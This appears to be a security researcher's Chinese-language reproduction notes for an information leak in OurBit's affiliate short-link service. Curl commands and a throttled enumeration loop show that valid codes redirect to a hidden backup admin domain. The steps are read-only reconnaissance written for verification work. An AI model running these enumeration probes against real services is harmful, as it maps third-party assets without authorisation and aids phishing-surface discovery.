# OurBit 推广子站短链 /a/{code}：匿名 code 有效性 oracle + 备用域泄露
# 结论：有效码 302 → https://affiliates.ourbit.io/dashboard
#       无效码 302 → https://affiliates.ourbit.com/
#       两域其余全部路径 → 401 62B 统一信封
# 性质：信息泄露（资产发现 / 短链枚举面），NOT open redirect。

## 0. 前置
# - 目标位于 Cloudflare（cf-cache-status: DYNAMIC），本机有系统代理时务必 --noproxy '*'
# - 只读 GET，串行 ≤1 req/3s
# - 无需任何凭据

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

## 1. 401 基线（必须先做，确认解析/代理没串）
curl --noproxy '*' -s -D- -o /dev/null -A "$UA" \
  https://promote.ourbit.com/zzq-e9f98d
# 期望：HTTP/2 401, content-length: 62
# body: {"success":false,"code":401,"message":"未登录","data":null}
# 基线 sha256 前 16 位 = 4b99c42cc6e36bda

## 2. 已知有效码
curl --noproxy '*' -s -D- -o /dev/null -A "$UA" \
  https://promote.ourbit.com/a/1
# 期望：HTTP/2 302, content-length: 0
#       location: https://affiliates.ourbit.io/dashboard
#       content-language: en-US, server: cloudflare, cf-cache-status: DYNAMIC

## 3. 对照：无效码兜底
curl --noproxy '*' -s -D- -o /dev/null -A "$UA" \
  https://promote.ourbit.com/a/2
# 期望：HTTP/2 302, location: https://affiliates.ourbit.com
# 实测 /a/3../a/10、/a/abc、/a/100 均同上 → 有效码区分成立

## 4. 姊妹域同形（共享短链服务，不是单域配置）
for h in comrade.ourbit.com; do
  curl --noproxy '*' -s -D- -o /dev/null -A "$UA" \
    -H "Host: $h" https://promote.ourbit.com/a/1 | grep -i '^location'
done
# 期望：location: https://affiliates.ourbit.io/dashboard

## 5. 排除开放重定向（关键，别误报）
curl --noproxy '*' -s -D- -o /dev/null -A "$UA" \
  "https://promote.ourbit.com/a/zzq?to=https://example.com/"
# 期望：location 仍是 https://affiliates.ourbit.com/ —— 参数不影响跳转目标

## 6. 低速率 code 枚举（oracle）
#    命中 affiliates.ourbit.io 的 code 即为有效短链
for c in $(seq 1 50) abc zzq; do
  loc=$(curl --noproxy '*' -s -D- -o /dev/null -A "$UA" \
        "https://promote.ourbit.com/a/$c" | tr -d '\r' | awk 'tolower($1)=="location:"{print $2}')
  case "$loc" in
    *affiliates.ourbit.io*) echo "[HIT] code=$c -> $loc" ;;
    *) : ;;   # 兜底 affiliates.ourbit.com，不算命中
  esac
  sleep 3
done

## 7. 判据汇总
# [成立] ① 401 基线 62B 一致  ② code=1 稳定 302 到 affiliates.ourbit.io/dashboard
#        ③ 无效码 302 到 affiliates.ourbit.com（两者可区分 = oracle）
#        ④ comrade 域行为一致  ⑤ ?to= 不影响 location（非 open redirect）
# [价值] 泄露的 affiliates.ourbit.io 未出现在 *.ourbit.com 测绘结果中，
#        是备用域 + 后台路径 /dashboard，可作资产定位/钓鱼面评估依据。
# [失败常见原因]
#        - 走系统代理 → Cloudflare 挑战，响应形状不是 401/302
#        - 把无效码兜底 302 当开放重定向（未做 ?to= 对照）
#        - 去枚举 /a/ 以外的路径并因 401 判定"路由不存在"（实际上全是统一鉴权信封）
# [交叉参考] 该两域 API 面已判死（全站 401 / 签名头不软化），见 kb 953，勿重复枚举。
